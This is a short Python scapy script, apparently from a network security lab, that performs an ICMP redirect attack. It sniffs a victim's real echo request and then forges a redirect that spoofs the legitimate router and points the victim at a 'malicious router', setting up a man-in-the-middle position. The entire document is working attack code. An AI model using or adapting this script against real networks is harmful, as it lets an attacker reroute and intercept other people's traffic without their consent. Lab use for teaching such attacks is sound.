#!/usr/bin/env python3
from scapy.all import *

# 1. Sniff ONE real echo request the victim is sending to 192.168.60.5
print("Waiting for a real packet from the victim...")
pkts = sniff(iface="eth0", count=1,
             filter="icmp and src host 10.9.0.5 and dst host 192.168.60.5")
real = pkts[0]
print("Captured a real packet, using it as ip2")

# 2. Build the redirect, enclosing the REAL packet as ip2
ip   = IP(src="10.9.0.11", dst="10.9.0.5")       # spoof the real router
icmp = ICMP(type=5, code=1)                       # redirect, host
icmp.gw = "10.9.0.111"                            # malicious router
ip2  = real[IP]                                   # the genuine triggering packet

send(ip/icmp/ip2)
print("Redirect sent.")